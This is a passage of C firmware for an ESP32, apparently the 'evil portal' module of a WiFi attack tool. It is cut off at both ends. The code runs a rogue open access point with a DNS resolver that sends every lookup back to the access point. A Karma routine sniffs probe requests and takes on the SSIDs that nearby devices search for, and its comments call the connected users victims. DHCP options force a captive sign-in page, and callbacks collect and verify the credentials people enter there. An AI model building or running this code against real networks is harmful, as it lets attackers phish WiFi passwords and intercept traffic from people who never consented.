    if(bind(s_dns_socket, (struct sockaddr*)&addr, sizeof(addr)) < 0) {
        ESP_LOGE(TAG, "DNS bind failed");
        close(s_dns_socket);
        s_dns_socket = -1;
        s_dns_task = NULL;
        vTaskDeleteWithCaps(NULL);
        return;
    }

    struct timeval tv = {.tv_sec = 0, .tv_usec = 200000};
    setsockopt(s_dns_socket, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    uint32_t ap_ip = 0;
    {
        esp_netif_ip_info_t info;
        if(s_ap_netif && esp_netif_get_ip_info(s_ap_netif, &info) == ESP_OK) {
            ap_ip = info.ip.addr;
        } else {
            ap_ip = htonl(EP_AP_IPV4);
        }
        ESP_LOGI(TAG, "DNS bound, redirecting to %u.%u.%u.%u",
                 (unsigned)(ap_ip & 0xff), (unsigned)((ap_ip >> 8) & 0xff),
                 (unsigned)((ap_ip >> 16) & 0xff), (unsigned)((ap_ip >> 24) & 0xff));
    }

    uint8_t buf[512];
    char domain[128];
    while(s_dns_run) {
        struct sockaddr_in src;
        socklen_t slen = sizeof(src);
        int n = recvfrom(s_dns_socket, buf, sizeof(buf), 0, (struct sockaddr*)&src, &slen);
        if(n < 12) continue;

        // Only handle standard queries (OPCODE=0, QR=0)
        if((buf[2] & 0xF8) != 0x00) continue;

        // Find end of QName
        int p = 12;
        size_t dlen = 0;
        while(p < n && buf[p] != 0) {
            uint8_t lbl = buf[p];
            if(lbl >= 0xC0) break; // compressed name not expected in question
            if(p + 1 + lbl > n) { p = n; break; }
            if(dlen) { if(dlen < sizeof(domain) - 1) domain[dlen++] = '.'; }
            for(int i = 0; i < lbl && dlen < sizeof(domain) - 1; i++) {
                domain[dlen++] = buf[p + 1 + i];
            }
            p += lbl + 1;
        }
        domain[dlen] = 0;
        if(p >= n || buf[p] != 0) continue;
        if(p + 5 > n) continue; // need null + QType + QClass

        uint16_t qtype = (buf[p + 1] << 8) | buf[p + 2];
        int qend = p + 1 + 4;

        bool is_a = (qtype == 1 || qtype == 255);

        // Captive-portal probe hosts must ALWAYS come back to the AP, even in
        // forward mode. If they are forwarded upstream the OS reaches the real
        // server through NAT, gets a genuine "online" answer, and never raises
        // its sign-in sheet — which is exactly the "no popup" symptom.
        bool force_hijack = dns_is_probe_host(domain);

        // FORWARD MODE: if bridge is active and an upstream DNS was provided,
        // proxy the raw query upstream and return the upstream's full answer.
        // Reuses buf for the upstream response (we've already used the query
        // bytes by the time we're recv'ing the response, so clobbering is safe).
        //
        // CRITICAL: must connect() the UDP socket BEFORE send() so lwIP picks
        // the source IP from the STA interface's route to upstream, not from
        // the AP interface (192.168.4.1). The upstream router will drop queries
        // sourced from a non-LAN IP, causing recvfrom to timeout silently.
        // Falls back to 1.1.1.1 (Cloudflare) if upstream DNS doesn't respond
        // -- some routers block direct DNS queries from non-LAN sources or
        // delegate DNS upstream rather than serving it themselves.
        uint32_t upstream = s_dns_upstream_ip_be;
        if(upstream != 0 && !force_hijack) {
            // Cache check first — iOS repeats the same query 2-3x in seconds.
            // Splice the requesting client's query ID (buf[0..1]) into the
            // cached response so the client recognizes it as their answer.
            uint8_t cached[512];
            int clen = dns_cache_lookup(domain, qtype, cached, sizeof(cached));
            if(clen > 0) {
                cached[0] = buf[0];
                cached[1] = buf[1];
                sendto(s_dns_socket, cached, clen, 0, (struct sockaddr*)&src, slen);
                ESP_LOGI(TAG, "DNS-cache q='%s' type=%u -> %d bytes (hit)", domain, qtype, clen);
                continue;
            }

            // Try Cloudflare (1.1.1.1) FIRST: it has predictably-fast response
            // times. Some consumer routers act as DNS proxies and take 5-15s
            // on cold-cache recursive lookups, which exceeds our per-target
            // timeout. Falling back to upstream second handles the case where
            // 1.1.1.1 is
            // blocked.
            uint32_t targets[2] = { htonl(0x01010101) /* 1.1.1.1 */, upstream };
            int got = 0;
            int got_len = 0;
            // Bind forward socket to STA interface IP so lwIP picks the right
            // source. Without this, in APSTA mode lwIP defaults to the AP-side
            // IP (192.168.4.1) as source, the upstream router sees a packet from
            // outside its subnet and drops it -> recvfrom timeouts.
            uint32_t sta_ip_be = 0;
            esp_netif_t* sta_netif = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
            if(sta_netif) {
                esp_netif_ip_info_t info = {0};
                if(esp_netif_get_ip_info(sta_netif, &info) == ESP_OK) {
                    sta_ip_be = info.ip.addr;
                }
            }
            for(int ti = 0; ti < 2 && !got; ti++) {
                int fwd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
                if(fwd < 0) break;
                struct timeval tv2 = {.tv_sec = 3, .tv_usec = 0};
                setsockopt(fwd, SOL_SOCKET, SO_RCVTIMEO, &tv2, sizeof(tv2));
                setsockopt(fwd, SOL_SOCKET, SO_SNDTIMEO, &tv2, sizeof(tv2));
                if(sta_ip_be != 0) {
                    struct sockaddr_in bind_addr = {0};
                    bind_addr.sin_family = AF_INET;
                    bind_addr.sin_addr.s_addr = sta_ip_be;
                    bind_addr.sin_port = 0;
                    // best-effort: an STA-IP binden; Fehler ist unkritisch (Forwarder laeuft trotzdem)
                    bind(fwd, (struct sockaddr*)&bind_addr, sizeof(bind_addr));
                }
                struct sockaddr_in dns_dst = {0};
                dns_dst.sin_family = AF_INET;
                dns_dst.sin_port = htons(53);
                dns_dst.sin_addr.s_addr = targets[ti];
                if(connect(fwd, (struct sockaddr*)&dns_dst, sizeof(dns_dst)) == 0) {
                    int sent = send(fwd, buf, n, 0);
                    if(sent == n) {
                        int rn = recv(fwd, buf, sizeof(buf), 0);
                        if(rn > 12) {
                            sendto(s_dns_socket, buf, rn, 0, (struct sockaddr*)&src, slen);
                            ESP_LOGI(TAG, "DNS-fwd q='%s' type=%u -> %d bytes from %u.%u.%u.%u",
                                     domain, qtype, rn,
                                     (unsigned)(targets[ti] & 0xff),
                                     (unsigned)((targets[ti] >> 8) & 0xff),
                                     (unsigned)((targets[ti] >> 16) & 0xff),
                                     (unsigned)((targets[ti] >> 24) & 0xff));
                            got = 1;
                            got_len = rn;
                        }
                    }
                }
                close(fwd);
            }
            if(got) {
                dns_cache_insert(domain, qtype, buf, got_len);
                continue;
            }
            ESP_LOGW(TAG, "DNS-fwd q='%s' FAILED (tried upstream %u.%u.%u.%u + 1.1.1.1, sta_ip=%u.%u.%u.%u), falling back to hijack",
                     domain,
                     (unsigned)(upstream & 0xff),
                     (unsigned)((upstream >> 8) & 0xff),
                     (unsigned)((upstream >> 16) & 0xff),
                     (unsigned)((upstream >> 24) & 0xff),
                     (unsigned)(sta_ip_be & 0xff),
                     (unsigned)((sta_ip_be >> 8) & 0xff),
                     (unsigned)((sta_ip_be >> 16) & 0xff),
                     (unsigned)((sta_ip_be >> 24) & 0xff));
            // Fall through to hijack as a safety net.
        }

        // HIJACK MODE: return AP IP for every A query so the client connects
        // back to our HTTP server for the captive portal.
        // Like Arduino's DNSServer: only flip QR bit and set ANCount,
        // keep OPCode/RD and other flags from the original request.
        buf[2] |= 0x80;            // QR = response
        buf[6] = 0; buf[7] = is_a ? 1 : 0; // ANCount
        buf[8] = 0; buf[9] = 0;            // NSCount
        buf[10] = 0; buf[11] = 0;          // ARCount

        int total;
        if(is_a) {
            if(qend + 16 > (int)sizeof(buf)) continue;
            buf[qend + 0]  = 0xC0;
            buf[qend + 1]  = 0x0C;        // pointer to QName
            buf[qend + 2]  = 0x00;
            buf[qend + 3]  = 0x01;        // Type A
            buf[qend + 4]  = 0x00;
            buf[qend + 5]  = 0x01;        // Class IN
            buf[qend + 6]  = 0x00;
            buf[qend + 7]  = 0x00;
            buf[qend + 8]  = 0x00;
            buf[qend + 9]  = 0x01;        // TTL 1s - so when bridge becomes active and
                                          // we switch to forward mode, any stale hijack
                                          // answers (192.168.4.1) the client cached during
                                          // captive portal expire almost immediately and
                                          // re-resolve to the real IP via forward.
            buf[qend + 10] = 0x00;
            buf[qend + 11] = 0x04;        // RDLENGTH = 4
            memcpy(&buf[qend + 12], &ap_ip, 4);
            total = qend + 16;
        } else {
            // For non-A queries: empty answer, just header + question
            total = qend;
        }

        ESP_LOGI(TAG, "DNS q='%s' type=%u -> %s",
                 domain, qtype, is_a ? "A" : "empty");

        sendto(s_dns_socket, buf, total, 0, (struct sockaddr*)&src, slen);
    }

    close(s_dns_socket);
    s_dns_socket = -1;
    s_dns_task = NULL;
    vTaskDeleteWithCaps(NULL);
}

// ---------------------------------------------------------------------------
// Karma: Probe-Requests sniffen waehrend die SoftAP laeuft, die meistgesuchten
// SSIDs ernten und die AP-SSID dynamisch darauf umstellen, damit Geraete ihr
// "bekanntes" (offenes) Netz sehen und automatisch auf das Captive-Portal
// joinen. Reconfig nur wenn kein Client verbunden ist (Opfer nicht kicken).
// ---------------------------------------------------------------------------

#define KARMA_MAX_SSIDS 24
#define KARMA_ROTATE_MS 6000   // Rotations-Intervall
#define KARMA_STALE_MS 180000  // SSIDs aelter als 3 min ignorieren

typedef struct {
    char ssid[33];
    uint16_t hits;
    uint32_t last_ms;
} KarmaEntry;

static portMUX_TYPE s_karma_mux = portMUX_INITIALIZER_UNLOCKED;
static KarmaEntry s_karma_tbl[KARMA_MAX_SSIDS];
static volatile uint16_t s_karma_count = 0;
static volatile bool s_karma_enabled = false;
static volatile bool s_karma_run = false;
static TaskHandle_t s_karma_task = NULL;
static char s_karma_base_ssid[33] = {0}; // Original-SSID, nicht ueberschreiben
static char s_karma_current[33] = {0};   // aktuell gespoofte SSID

// Promiscuous-RX-Callback (WiFi-Task-Kontext): Probe-Requests parsen und die
// gesuchte SSID in die Harvest-Tabelle aufnehmen.
static void karma_promisc_cb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if(type != WIFI_PKT_MGMT || !s_karma_enabled) return;
    const wifi_promiscuous_pkt_t* p = (const wifi_promiscuous_pkt_t*)buf;
    const uint8_t* fr = p->payload;
    int len = p->rx_ctrl.sig_len;
    if(len < 26) return;
    // Frame Control: Type=Mgmt(0) Subtype=ProbeReq(4) -> Byte0 == 0x40.
    if((fr[0] & 0xFC) != 0x40) return;
    // Tagged params ab Offset 24, SSID = Element-ID 0.
    if(fr[24] != 0) return;
    uint8_t slen = fr[25];
    if(slen == 0 || slen > 32) return; // Wildcard/Broadcast oder ungueltig
    if(26 + slen > len) return;

    char ssid[33];
    memcpy(ssid, &fr[26], slen);
    ssid[slen] = 0;
    if(s_karma_base_ssid[0] && strcmp(ssid, s_karma_base_ssid) == 0) return;

    uint32_t now = esp_log_timestamp();
    portENTER_CRITICAL(&s_karma_mux);
    int found = -1, weakest = 0;
    for(int i = 0; i < (int)s_karma_count; i++) {
        if(strcmp(s_karma_tbl[i].ssid, ssid) == 0) {
            found = i;
            break;
        }
        if(s_karma_tbl[i].hits < s_karma_tbl[weakest].hits) weakest = i;
    }
    if(found >= 0) {
        if(s_karma_tbl[found].hits < 0xFFFF) s_karma_tbl[found].hits++;
        s_karma_tbl[found].last_ms = now;
    } else if(s_karma_count < KARMA_MAX_SSIDS) {
        KarmaEntry* e = &s_karma_tbl[s_karma_count++];
        strncpy(e->ssid, ssid, sizeof(e->ssid) - 1);
        e->ssid[sizeof(e->ssid) - 1] = 0;
        e->hits = 1;
        e->last_ms = now;
    } else {
        // Tabelle voll: schwaechsten Eintrag verdraengen.
        KarmaEntry* e = &s_karma_tbl[weakest];
        strncpy(e->ssid, ssid, sizeof(e->ssid) - 1);
        e->ssid[sizeof(e->ssid) - 1] = 0;
        e->hits = 1;
        e->last_ms = now;
    }
    portEXIT_CRITICAL(&s_karma_mux);
}

// Setzt die SoftAP-SSID neu (offen, gleicher Kanal). Laeuft im Karma-Task.
static void karma_apply_ssid(const char* ssid) {
    wifi_config_t ap_cfg = {0};
    strncpy((char*)ap_cfg.ap.ssid, ssid, 32);
    ap_cfg.ap.ssid_len = strlen(ssid);
    ap_cfg.ap.channel = s_channel ? s_channel : 1;
    ap_cfg.ap.authmode = WIFI_AUTH_OPEN;
    ap_cfg.ap.max_connection = 4;
    ap_cfg.ap.beacon_interval = 100;
    esp_err_t err = esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
    if(err == ESP_OK) {
        strncpy(s_karma_current, ssid, sizeof(s_karma_current) - 1);
        s_karma_current[sizeof(s_karma_current) - 1] = 0;
        ESP_LOGI(TAG, "[karma] AP-SSID -> '%s'", ssid);
    } else {
        ESP_LOGW(TAG, "[karma] set_config: %s", esp_err_to_name(err));
    }
}

static void karma_task(void* param) {
    (void)param;
    ESP_LOGI(TAG, "[karma] task start");
    while(s_karma_run) {
        for(int i = 0; i < KARMA_ROTATE_MS / 100 && s_karma_run; i++) {
            vTaskDelay(pdMS_TO_TICKS(100));
        }
        if(!s_karma_run) break;
        if(s_paused) continue;

        // Kein SSID-Wechsel solange ein Opfer verbunden ist.
        wifi_sta_list_t sl;
        if(esp_wifi_ap_get_sta_list(&sl) == ESP_OK && sl.num > 0) continue;

        uint32_t now = esp_log_timestamp();
        char best[33] = {0};
        uint16_t best_hits = 0;
        portENTER_CRITICAL(&s_karma_mux);
        for(int i = 0; i < (int)s_karma_count; i++) {
            if(now - s_karma_tbl[i].last_ms > KARMA_STALE_MS) continue;
            if(s_karma_tbl[i].hits > best_hits) {
                best_hits = s_karma_tbl[i].hits;
                strncpy(best, s_karma_tbl[i].ssid, sizeof(best) - 1);
                best[sizeof(best) - 1] = 0;
            }
        }
        portEXIT_CRITICAL(&s_karma_mux);

        if(best[0] && strcmp(best, s_karma_current) != 0) {
            karma_apply_ssid(best);
        }
    }
    ESP_LOGI(TAG, "[karma] task stop");
    s_karma_task = NULL;
    vTaskDelete(NULL);
}

static void karma_start(const char* base_ssid) {
    portENTER_CRITICAL(&s_karma_mux);
    s_karma_count = 0;
    portEXIT_CRITICAL(&s_karma_mux);
    strncpy(s_karma_base_ssid, base_ssid ? base_ssid : "", sizeof(s_karma_base_ssid) - 1);
    s_karma_base_ssid[sizeof(s_karma_base_ssid) - 1] = 0;
    strncpy(s_karma_current, base_ssid ? base_ssid : "", sizeof(s_karma_current) - 1);
    s_karma_current[sizeof(s_karma_current) - 1] = 0;

    wifi_promiscuous_filter_t filt = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(karma_promisc_cb);
    esp_err_t err = esp_wifi_set_promiscuous(true);
    if(err != ESP_OK) {
        ESP_LOGW(TAG, "[karma] set_promiscuous: %s", esp_err_to_name(err));
        return;
    }
    s_karma_enabled = true;
    s_karma_run = true;
    if(xTaskCreate(karma_task, "EpKarma", 3072, NULL, 4, &s_karma_task) != pdPASS) {
        ESP_LOGE(TAG, "[karma] task create FAILED");
        s_karma_run = false;
        s_karma_enabled = false;
        esp_wifi_set_promiscuous(false);
    }
}

static void karma_stop(void) {
    if(!s_karma_enabled && !s_karma_task) return;
    s_karma_run = false;
    s_karma_enabled = false;
    while(s_karma_task) vTaskDelay(pdMS_TO_TICKS(10));
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    portENTER_CRITICAL(&s_karma_mux);
    s_karma_count = 0;
    portEXIT_CRITICAL(&s_karma_mux);
    s_karma_base_ssid[0] = 0;
    s_karma_current[0] = 0;
}

uint16_t wlan_hal_evil_portal_karma_get_ssid_count(void) {
    return s_karma_count;
}

bool wlan_hal_evil_portal_karma_get_current(char* out, size_t out_size) {
    if(!out || out_size == 0) return false;
    if(!s_karma_enabled || !s_karma_current[0]) {
        out[0] = 0;
        return false;
    }
    strncpy(out, s_karma_current, out_size - 1);
    out[out_size - 1] = 0;
    return true;
}

// Tear down this session's AP netif and portal event handlers. Called both on
// normal stop and on a failed start so no stale netif/handlers survive into a
// later session whose default event loop may be a different one.
static void evil_portal_release_ap(void) {
    if(s_event_handlers_registered) {
        esp_event_handler_unregister(WIFI_EVENT, ESP_EVENT_ANY_ID, &evil_ap_event_handler);
        esp_event_handler_unregister(IP_EVENT, IP_EVENT_AP_STAIPASSIGNED, &evil_ap_event_handler);
        s_event_handlers_registered = false;
    }
    if(s_ap_netif) {
        esp_netif_destroy_default_wifi(s_ap_netif);
        s_ap_netif = NULL;
    }
    s_ap_started = false;
}

typedef struct {
    const WlanHalEvilPortalConfig* cfg;
    bool result;
} EpStartArgs;

static void evil_portal_start_worker(void* arg) {
    EpStartArgs* sa = arg;
    const WlanHalEvilPortalConfig* cfg = sa->cfg;
    sa->result = false;
    bool wifi_inited = false;
    bool wifi_started = false;
    const char* fail_stage = "unknown";
    esp_err_t err = ESP_OK;
    s_last_error = NULL;

    ESP_LOGI(TAG, "[worker] start: ssid='%s' ch=%u html_len=%u",
             cfg->ssid, cfg->channel, (unsigned)cfg->html_len);

    // The default event loop can be deleted between sessions (wlan_hal_stop()
    // deletes it when it owns it), so never cache "netif done" across starts:
    // re-create/validate lwIP and the loop on every bring-up.
    err = esp_netif_init();
    if(err != ESP_OK && err != ESP_ERR_INVALID_STATE) {
        ESP_LOGE(TAG, "  esp_netif_init: %s", esp_err_to_name(err));
        s_last_error = "netif init";
        return;
    }
    err = esp_event_loop_create_default();
    if(err != ESP_OK && err != ESP_ERR_INVALID_STATE) {
        ESP_LOGE(TAG, "  event_loop_create_default: %s", esp_err_to_name(err));
        s_last_error = "event loop";
        return;
    }

    // One fresh AP netif per session. Never reuse a netif left over from an
    // earlier run: if the default event loop was torn down in between, its
    // DHCPS status says INIT and esp_netif_dhcps_start() silently does nothing.
    if(s_ap_netif) {
        evil_portal_release_ap();
    }
    ESP_LOGI(TAG, "[worker] creating default AP netif");
    s_ap_netif = esp_netif_create_default_wifi_ap();
    if(!s_ap_netif) {
        ESP_LOGE(TAG, "  AP netif alloc FAILED");
        s_last_error = "netif alloc";
        return;
    }

    fail_stage = "dhcps prestop";
    err = esp_netif_dhcps_stop(s_ap_netif);
    if(err != ESP_OK && err != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) {
        ESP_LOGE(TAG, "  dhcps pre-stop: %s", esp_err_to_name(err));
        goto fail;
    }
    // RFC 1918 private subnet (matches ESP-IDF SoftAP default and Hotspot
    // Arcade). Public 172.0.0.0/8 leases are mishandled by some phones.
    esp_netif_ip_info_t ip_info = {0};
    IP4_ADDR(&ip_info.ip, 192, 168, 4, 1);
    IP4_ADDR(&ip_info.gw, 192, 168, 4, 1);
    IP4_ADDR(&ip_info.netmask, 255, 255, 255, 0);
    err = esp_netif_set_ip_info(s_ap_netif, &ip_info);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  set_ip_info: %s", esp_err_to_name(err));
        fail_stage = "set ip";
        goto fail;
    }
    ESP_LOGI(TAG, "[worker] AP IP set to " EP_AP_IP_STR "/24: ok");

    ESP_LOGI(TAG, "[worker] esp_wifi_init");
    wifi_init_config_t wcfg = WIFI_INIT_CONFIG_DEFAULT();
    // Interner DRAM ist mit BLE-Restore + httpd extrem knapp. Die Default-
    // RX/TX-Buffer (static_rx=10*1600 + dynamic_rx=32) sprengen den Heap
    // ("wifi:malloc buffer fail" -> ESP_ERR_NO_MEM). Gleiches Trimming wie
    // im STA-Pfad (wlan_hal.c) — für einen Captive-AP völlig ausreichend.
    wcfg.static_rx_buf_num = 2;
    wcfg.dynamic_rx_buf_num = 4;
    wcfg.dynamic_tx_buf_num = 8;
    // ESP-IDF recommends >=6 static RX buffers unless AMPDU is off; disabling
    // AMPDU/NVS makes the 2/4/8 trim safe for association + DHCP and saves RAM.
    wcfg.ampdu_rx_enable = 0;
    wcfg.ampdu_tx_enable = 0;
    wcfg.nvs_enable = 0;
    err = esp_wifi_init(&wcfg);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  wifi_init: %s", esp_err_to_name(err));
        fail_stage = "wifi init";
        goto fail;
    }
    wifi_inited = true;
    esp_wifi_set_storage(WIFI_STORAGE_RAM);

    wifi_config_t ap_cfg = {0};
    size_t ssid_len = strlen(cfg->ssid);
    if(ssid_len > sizeof(ap_cfg.ap.ssid)) ssid_len = sizeof(ap_cfg.ap.ssid);
    memcpy(ap_cfg.ap.ssid, cfg->ssid, ssid_len);
    ap_cfg.ap.ssid_len = (uint8_t)ssid_len;
    ap_cfg.ap.channel = cfg->channel ? cfg->channel : 1;
    ap_cfg.ap.authmode = WIFI_AUTH_OPEN;
    ap_cfg.ap.max_connection = 4;
    ap_cfg.ap.beacon_interval = 100;

    wifi_mode_t mode = cfg->verify_creds ? WIFI_MODE_APSTA : WIFI_MODE_AP;
    ESP_LOGI(TAG, "[worker] esp_wifi_set_mode(%s)", cfg->verify_creds ? "APSTA" : "AP");
    err = esp_wifi_set_mode(mode);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  set_mode: %s", esp_err_to_name(err));
        fail_stage = "set mode";
        goto fail;
    }

    ESP_LOGI(TAG, "[worker] esp_wifi_set_config: ssid='%s' ch=%u", cfg->ssid, ap_cfg.ap.channel);
    err = esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  set_config: %s", esp_err_to_name(err));
        fail_stage = "set config";
        goto fail;
    }

    if(!s_event_handlers_registered) {
        esp_err_t h1 = esp_event_handler_register(
            WIFI_EVENT, ESP_EVENT_ANY_ID, &evil_ap_event_handler, NULL);
        esp_err_t h2 = esp_event_handler_register(
            IP_EVENT, IP_EVENT_AP_STAIPASSIGNED, &evil_ap_event_handler, NULL);
        if(h1 != ESP_OK || h2 != ESP_OK) {
            ESP_LOGE(TAG, "  AP/IP event handlers: %s / %s",
                     esp_err_to_name(h1), esp_err_to_name(h2));
            fail_stage = "handlers";
            if(h1 == ESP_OK) {
                esp_event_handler_unregister(
                    WIFI_EVENT, ESP_EVENT_ANY_ID, &evil_ap_event_handler);
            }
            if(h2 == ESP_OK) {
                esp_event_handler_unregister(
                    IP_EVENT, IP_EVENT_AP_STAIPASSIGNED, &evil_ap_event_handler);
            }
            goto fail;
        }
        s_event_handlers_registered = true;
        ESP_LOGI(TAG, "[worker] AP/IP event handlers registered");
    }

    // AP_START must be processed before touching DHCPS: the default Wi-Fi
    // handler brings the lwIP netif up there, and esp_netif_dhcps_start()
    // silently leaves DHCPS in INIT (never starts it) if the netif is not up.
    s_ap_started = false;
    ESP_LOGI(TAG, "[worker] esp_wifi_start");
    err = esp_wifi_start();
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  wifi_start: %s", esp_err_to_name(err));
        fail_stage = "wifi start";
        goto fail;
    }
    wifi_started = true;

    bool ap_ready = false;
    for(int i = 0; i < 100; i++) { // up to 1 s for AP_START + netif up
        if(s_ap_started && esp_netif_is_netif_up(s_ap_netif)) {
            ap_ready = true;
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if(!ap_ready) {
        ESP_LOGE(TAG, "  AP start timeout (event=%d netif_up=%d)",
                 (int)s_ap_started, (int)esp_netif_is_netif_up(s_ap_netif));
        fail_stage = "AP timeout";
        goto fail;
    }
    ESP_LOGI(TAG, "[worker] AP_START processed, netif up");

    // Stop DHCPS so we can set captive-portal URI (RFC 8910 / DHCP option 114)
    // which iOS 14+/Android 11+ use to open the CNA window directly.
    err = esp_netif_dhcps_stop(s_ap_netif);
    if(err != ESP_OK && err != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) {
        ESP_LOGE(TAG, "  dhcps_stop: %s", esp_err_to_name(err));
        fail_stage = "dhcps stop";
        goto fail;
    }

    // DHCP option 6 (DNS server): advertise the AP itself. Without it, the
    // client may keep using its previous resolver (or the upstream router in
    // APSTA/bridge mode), so captive-portal probes resolve to the REAL hosts
    // through NAT, the OS gets a genuine "online" answer, and no sign-in
    // sheet ever appears. Pointing DNS at the AP is what routes every probe
    // into our hijacking resolver -> 302 -> portal.
    esp_netif_ip_info_t ap_info = {0};
    err = esp_netif_get_ip_info(s_ap_netif, &ap_info);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  get_ip_info: %s", esp_err_to_name(err));
        fail_stage = "get ip";
        goto fail;
    }
    esp_netif_dns_info_t dns_self = {0};
    dns_self.ip.type = ESP_IPADDR_TYPE_V4;
    dns_self.ip.u_addr.ip4.addr = ap_info.ip.addr;
    err = esp_netif_set_dns_info(s_ap_netif, ESP_NETIF_DNS_MAIN, &dns_self);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  set_dns_info: %s", esp_err_to_name(err));
        fail_stage = "set dns";
        goto fail;
    }
    // ESP_NETIF_DOMAIN_NAME_SERVER is a one-byte DHCPS offer flag, not the
    // DNS address itself. Passing dns_info_t here read its first byte
    // (address family == 0) and cleared the offer, so clients kept their
    // previous resolver: probes reached the real internet, the OS saw
    // "online", and no sign-in sheet appeared. Set the AP resolver with
    // esp_netif_set_dns_info (as Hotspot Arcade's ap_announce_portal does),
    // then enable DHCP option 6 with DHCPS_OFFER_DNS.
    uint8_t dhcps_offer = 0x02; // DHCPS_OFFER_DNS
    err = esp_netif_dhcps_option(
        s_ap_netif, ESP_NETIF_OP_SET, ESP_NETIF_DOMAIN_NAME_SERVER, &dhcps_offer,
        sizeof(dhcps_offer));
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  DHCP option 6: %s", esp_err_to_name(err));
        fail_stage = "opt 6";
        goto fail;
    }
    ESP_LOGI(TAG, "[worker] DHCP option 6 (DNS=AP) set: ok");

    // DHCP option 114 must be the captive API endpoint, NOT the portal page:
    // an HTML answer at this URL makes the OS discard the API and only sniff
    // probes (no persistent "Log In" entry in network settings). Static storage:
    // the DHCPS option keeps a pointer to this string while the AP is up.
    static char captive_url[] = "http://" EP_AP_IP_STR "/captive-api";
    err = esp_netif_dhcps_option(
        s_ap_netif, ESP_NETIF_OP_SET, ESP_NETIF_CAPTIVEPORTAL_URI,
        captive_url, sizeof(captive_url) - 1);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  DHCP option 114: %s", esp_err_to_name(err));
        fail_stage = "opt 114";
        goto fail;
    }
    ESP_LOGI(TAG, "[worker] DHCP option 114 set: url=%s", captive_url);

    err = esp_netif_dhcps_start(s_ap_netif);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  dhcps_start: %s", esp_err_to_name(err));
        fail_stage = "dhcps start";
        goto fail;
    }
    ESP_LOGI(TAG, "[worker] DHCPS started");

    s_channel = ap_cfg.ap.channel;
    s_cred_cb = cfg->cred_cb;
    s_cred_cb_ctx = cfg->cred_cb_ctx;
    s_valid_cb = cfg->valid_cb;
    s_valid_cb_ctx = cfg->valid_cb_ctx;
    s_busy_cb = cfg->busy_cb;
    s_busy_cb_ctx = cfg->busy_cb_ctx;
    s_verify_creds_enabled = cfg->verify_creds;
    s_bridge_redirect = cfg->bridge_redirect;
    s_creds_already_valid = false;
    s_cred_count = 0;

    if(s_router_ssid_options) {
        free(s_router_ssid_options);
        s_router_ssid_options = NULL;
    }
    if(cfg->router_ssid_options && cfg->router_ssid_options[0]) {
        size_t n = strlen(cfg->router_ssid_options);
        s_router_ssid_options = malloc(n + 1);
        if(s_router_ssid_options) {
            memcpy(s_router_ssid_options, cfg->router_ssid_options, n + 1);
        }
    }

    if(s_html_buf) {
        free(s_html_buf);
        s_html_buf = NULL;
        s_html_len = 0;
    }
    if(cfg->html && cfg->html_len > 0) {
        s_html_buf = malloc(cfg->html_len + 1);
        if(s_html_buf) {
            memcpy(s_html_buf, cfg->html, cfg->html_len);
            s_html_buf[cfg->html_len] = 0;
            s_html_len = cfg->html_len;
            ESP_LOGI(TAG, "[worker] HTML buffered: %u bytes", (unsigned)s_html_len);
        } else {
            ESP_LOGE(TAG, "[worker] HTML buffer alloc failed");
        }
    }

    // Always begin in DNS hijack mode. A stale upstream from a previous bridge
    // session would forward the OS probes to the real internet, so the captive
    // portal would never be detected on this run and no sign-in sheet would pop.
    s_dns_upstream_ip_be = 0;
    dns_cache_clear();

    ESP_LOGI(TAG, "[worker] starting HTTP server");
    if(!start_http()) {
        fail_stage = "http";
        goto fail;
    }

    ESP_LOGI(TAG, "[worker] starting DNS task");
    s_dns_run = true;
    // This board has NO PSRAM, so the DNS task stack must come from internal RAM
    // (the original MALLOC_CAP_SPIRAM always failed here → "DNS task create
    // FAILED" → portal never started). vTaskDeleteWithCaps() at self-delete frees
    // it regardless of the caps used at creation.
    if(xTaskCreateWithCaps(
           dns_task, "EpDns", DNS_TASK_STACK, NULL, 4, &s_dns_task,
           MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT) != pdPASS) {
        ESP_LOGE(TAG, "  DNS task create FAILED");
        s_dns_run = false;
        fail_stage = "dns task";
        goto fail;
    }

    if(cfg->karma) {
        ESP_LOGI(TAG, "[worker] enabling Karma");
        karma_start(cfg->ssid);
    }

    s_running = true;
    sa->result = true;

    esp_netif_ip_info_t info;
    if(s_ap_netif && esp_netif_get_ip_info(s_ap_netif, &info) == ESP_OK) {
        uint32_t ip = info.ip.addr;
        ESP_LOGI(TAG, "[worker] AP IP=%u.%u.%u.%u",
                 (unsigned)(ip & 0xff), (unsigned)((ip >> 8) & 0xff),
                 (unsigned)((ip >> 16) & 0xff), (unsigned)((ip >> 24) & 0xff));
    }

    ESP_LOGI(TAG, "[worker] Evil Portal ACTIVE: SSID='%s' Ch=%u",
             cfg->ssid, ap_cfg.ap.channel);
    s_last_error = NULL;
    return;

fail:
    s_last_error = fail_stage;
    ESP_LOGW(TAG, "[worker] start FAILED at %s, cleaning up", fail_stage);
    if(wifi_started) esp_wifi_stop();
    if(wifi_inited) esp_wifi_deinit();
    evil_portal_release_ap();
    stop_http();
    if(s_html_buf) {
        free(s_html_buf);
        s_html_buf = NULL;
        s_html_len = 0;
    }
    if(s_router_ssid_options) {
        free(s_router_ssid_options);
        s_router_ssid_options = NULL;
    }
    s_cred_cb = NULL;
    s_cred_cb_ctx = NULL;
